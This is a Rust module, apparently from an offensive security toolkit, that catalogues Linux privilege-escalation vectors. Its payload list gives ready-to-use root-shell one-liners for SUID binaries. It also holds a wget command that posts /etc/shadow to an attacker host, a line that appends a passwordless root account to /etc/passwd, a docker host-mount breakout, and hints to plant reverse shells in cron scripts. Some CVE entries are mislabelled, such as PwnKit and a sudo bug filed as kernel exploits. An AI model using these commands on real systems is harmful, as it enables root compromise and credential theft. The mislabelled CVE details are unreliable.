//! Linux privilege escalation — SUID, capabilities, cron, kernel, sudo, PATH, Docker, NFS.

use serde::{Deserialize, Serialize};

/// Linux privilege escalation vector.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LinuxPrivEsc {
    /// Vector name.
    pub name: String,
    /// Category.
    pub category: LinuxEscCategory,
    /// Command to check.
    pub check_command: String,
    /// Exploit command (if applicable).
    pub exploit_hint: String,
    /// MITRE technique.
    pub mitre_technique: String,
    /// Likelihood of success.
    pub likelihood: u8,
}

/// Linux escalation categories.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub enum LinuxEscCategory {
    /// SUID/SGID abuse.
    Suid,
    /// Sudo misconfiguration.
    Sudo,
    /// Capabilities.
    Capabilities,
    /// Cron job abuse.
    Cron,
    /// Kernel exploit.
    KernelExploit,
    /// PATH hijacking.
    PathHijack,
    /// NFS root squashing.
    Nfs,
    /// Docker breakout.
    Docker,
    /// Writable scripts/configs.
    WritableFiles,
    /// Wildcard injection.
    WildcardInjection,
}

/// GTFOBins — binaries that can be abused for priv esc when SUID.
pub fn gtfobins() -> Vec<(&'static str, &'static str)> {
    vec![
        ("bash", "bash -p"),
        ("python", "python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"),
        ("python3", "python3 -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"),
        ("perl", "perl -e 'exec \"/bin/sh\";'"),
        ("ruby", "ruby -e 'exec \"/bin/sh\"'"),
        ("vim", "vim -c ':!/bin/sh'"),
        ("find", "find . -exec /bin/sh \\; -quit"),
        ("nmap", "nmap --interactive (then !sh)"),
        ("awk", "awk 'BEGIN {system(\"/bin/sh\")}'"),
        ("less", "less /etc/passwd (then !/bin/sh)"),
        ("more", "more /etc/passwd (then !/bin/sh)"),
        ("nano", "nano (Ctrl+R, Ctrl+X, then command)"),
        ("cp", "cp /bin/bash /tmp/bash; chmod +s /tmp/bash"),
        ("mv", "mv /bin/bash /tmp/bash_bak"),
        ("env", "env /bin/sh -p"),
        ("tar", "tar cf /dev/null test --checkpoint=1 --checkpoint-action=exec=/bin/sh"),
        ("zip", "zip /tmp/test.zip /etc/passwd -T --unzip-command='sh -c /bin/sh'"),
        ("gcc", "gcc -wrapper /bin/sh,-s ."),
        ("node", "node -e 'child_process.spawn(\"/bin/sh\", {stdio: [0,1,2]})'"),
        ("php", "php -r 'system(\"/bin/sh\");'"),
        ("lua", "lua -e 'os.execute(\"/bin/sh\")'"),
        ("wget", "wget --post-file=/etc/shadow attacker_ip"),
        ("curl", "curl file:///etc/shadow"),
        ("dd", "dd if=/etc/shadow"),
        ("tee", "echo 'hacker::0:0::/root:/bin/bash' | tee -a /etc/passwd"),
        ("strace", "strace -o /dev/null /bin/sh"),
        ("ltrace", "ltrace -e '' /bin/sh"),
        ("screen", "screen (if SUID)"),
        ("docker", "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"),
        ("pkexec", "pkexec /bin/sh (CVE-2021-4034)"),
    ]
}

/// Linux kernel exploits database.
pub fn kernel_exploits() -> Vec<(&'static str, &'static str, &'static str)> {
    vec![
        ("CVE-2021-4034", "PwnKit (pkexec)", "Linux kernel all versions with polkit"),
        ("CVE-2022-0847", "DirtyPipe", "Linux 5.8 - 5.16.11"),
        ("CVE-2021-3156", "Baron Samedit (sudo)", "sudo < 1.9.5p2"),
        ("CVE-2022-2588", "Dirty Cred", "Linux 5.8+"),
        ("CVE-2016-5195", "Dirty COW", "Linux 2.6.22 - 4.8.3"),
        ("CVE-2019-13272", "PTRACE_TRACEME", "Linux < 5.1.17"),
        ("CVE-2021-22555", "Netfilter heap OOB", "Linux 2.6.19 - 5.12"),
        ("CVE-2022-34918", "Netfilter nf_tables", "Linux 5.18.1"),
    ]
}

/// Check for common Linux priv esc vectors.
pub fn linux_checks() -> Vec<LinuxPrivEsc> {
    vec![
        LinuxPrivEsc { name: "SUID binaries".into(), category: LinuxEscCategory::Suid, check_command: "find / -perm -4000 -type f 2>/dev/null".into(), exploit_hint: "Check against GTFOBins list".into(), mitre_technique: "T1548.001".into(), likelihood: 7 },
        LinuxPrivEsc { name: "Sudo misconfig".into(), category: LinuxEscCategory::Sudo, check_command: "sudo -l".into(), exploit_hint: "Look for NOPASSWD, env_keep, LD_PRELOAD".into(), mitre_technique: "T1548.003".into(), likelihood: 8 },
        LinuxPrivEsc { name: "Capabilities".into(), category: LinuxEscCategory::Capabilities, check_command: "getcap -r / 2>/dev/null".into(), exploit_hint: "cap_setuid+ep on python/perl = root".into(), mitre_technique: "T1548".into(), likelihood: 5 },
        LinuxPrivEsc { name: "Writable cron jobs".into(), category: LinuxEscCategory::Cron, check_command: "ls -la /etc/cron* /var/spool/cron/crontabs".into(), exploit_hint: "Modify cron script to add reverse shell".into(), mitre_technique: "T1053.003".into(), likelihood: 6 },
        LinuxPrivEsc { name: "Docker group".into(), category: LinuxEscCategory::Docker, check_command: "id | grep docker".into(), exploit_hint: "docker run -v /:/mnt --rm -it alpine chroot /mnt sh".into(), mitre_technique: "T1611".into(), likelihood: 9 },
        LinuxPrivEsc { name: "Writable /etc/passwd".into(), category: LinuxEscCategory::WritableFiles, check_command: "ls -la /etc/passwd".into(), exploit_hint: "Add root-level user to /etc/passwd".into(), mitre_technique: "T1098".into(), likelihood: 9 },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_gtfobins_count() {
        assert!(gtfobins().len() >= 25);
    }

    #[test]
    fn test_kernel_exploits() {
        assert!(kernel_exploits().len() >= 6);
        assert!(kernel_exploits().iter().any(|(cve, _, _)| *cve == "CVE-2022-0847"));
    }

    #[test]
    fn test_linux_checks() {
        let checks = linux_checks();
        assert!(checks.len() >= 5);
        assert!(checks.iter().any(|c| c.category == LinuxEscCategory::Docker));
    }
}
